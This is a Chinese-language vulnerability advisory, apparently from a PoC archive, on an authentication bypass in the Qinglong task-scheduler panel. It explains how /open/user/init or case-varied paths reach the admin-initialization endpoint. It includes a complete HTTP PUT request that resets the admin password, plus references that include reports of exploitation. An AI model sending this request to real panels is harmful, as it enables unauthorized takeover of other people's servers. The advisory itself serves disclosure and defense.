---
title: 青龙-定时任务管理面板 /open/user/init 权限绕过漏洞
cve: ''
severity: 严重
type: 权限绕过,热点
vendor: ''
product: 青龙
published: '2026-03-02'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/eaeUtyszIAb3GC4pa58QNqfpahLWJlLlsLOpF6jMOwyr_FYi8sHTxBJCMK0i_GJrlRkXl_OvmGizTBX-QBEniwDYxf0PrR6dcrwHy4Gx9X9EEB8z5gs_gL18V7Mq
references:
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/qinglong-auth-bypass2rce/%E9%9D%92%E9%BE%99(qinglong)%E9%9D%A2%E6%9D%BF%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E8%87%B4%E6%9C%AA%E6%8E%88%E6%9D%83%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C(RCE)%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90%E5%A4%8D%E7%8E%B0.md
- https://github.com/whyour/qinglong/issues/2934
- https://github.com/whyour/qinglong/issues/2933
- https://zhuanlan.zhihu.com/p/2010711333633537126
- https://zhuanlan.zhihu.com/p/2012159008597894168
- https://snyk.io/blog/qinglong-task-scheduler-rce-vulnerabilities/
- https://emcreative.eastmoney.com/app_fortune/article/index.html?artCode=20260306140307536921460&postId=1675688311
- https://www.scworld.com/brief/hackers-exploit-qinglong-vulnerabilities-to-deploy-cryptominers
---

# 青龙-定时任务管理面板 /open/user/init 权限绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/eaeUtyszIAb3GC4pa58QNqfpahLWJlLlsLOpF6jMOwyr_FYi8sHTxBJCMK0i_GJrlRkXl_OvmGizTBX-QBEniwDYxf0PrR6dcrwHy4Gx9X9EEB8z5gs_gL18V7Mq) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：权限绕过,热点
- **影响产品**：青龙
- **收录日期**：2026-03-02
- **PoC 状态**：Public

## 描述

青龙定时任务管理面板存在权限绕过漏洞。攻击者可通过路径大小写变体（如/API/替代/api/）绕过认证访问受保护接口，通过访问 /open/user/init 路径，攻击者可以绕过权限校验机制，后端会将请求重写到 /api/user/init，允许攻击者通过该接口重置管理员密码并获得合法的登录 Token。由于此接口未做有效权限验证，攻击者可通过构造请求直接初始化用户密码，进而登录系统，获得管理员权限。

## PoC

```http
PUT /open/user/init HTTP/1.1
Host: 
User-Agent: python-requests/2.32.4
Accept-Encoding: gzip, deflate, br, zstd
Accept: */*
Connection: keep-alive
Content-Length: 47
Content-Type: application/json

{"username": "admin", "password": "qwertyuiop"}
```

独立文件：[`pocs/2026/2026_青龙-定时任务管理面板-open-user-init-权限绕过漏洞.http`](../../pocs/2026/2026_青龙-定时任务管理面板-open-user-init-权限绕过漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/qinglong-auth-bypass2rce/%E9%9D%92%E9%BE%99(qinglong)%E9%9D%A2%E6%9D%BF%E6%9D%83%E9%99%90%E7%BB%95%E8%BF%87%E8%87%B4%E6%9C%AA%E6%8E%88%E6%9D%83%E8%BF%9C%E7%A8%8B%E4%BB%A3%E7%A0%81%E6%89%A7%E8%A1%8C(RCE)%E6%BC%8F%E6%B4%9E%E5%88%86%E6%9E%90%E5%A4%8D%E7%8E%B0.md
- https://github.com/whyour/qinglong/issues/2934
- https://github.com/whyour/qinglong/issues/2933
- https://zhuanlan.zhihu.com/p/2010711333633537126
- https://zhuanlan.zhihu.com/p/2012159008597894168
- https://snyk.io/blog/qinglong-task-scheduler-rce-vulnerabilities/
- https://emcreative.eastmoney.com/app_fortune/article/index.html?artCode=20260306140307536921460&postId=1675688311
- https://www.scworld.com/brief/hackers-exploit-qinglong-vulnerabilities-to-deploy-cryptominers
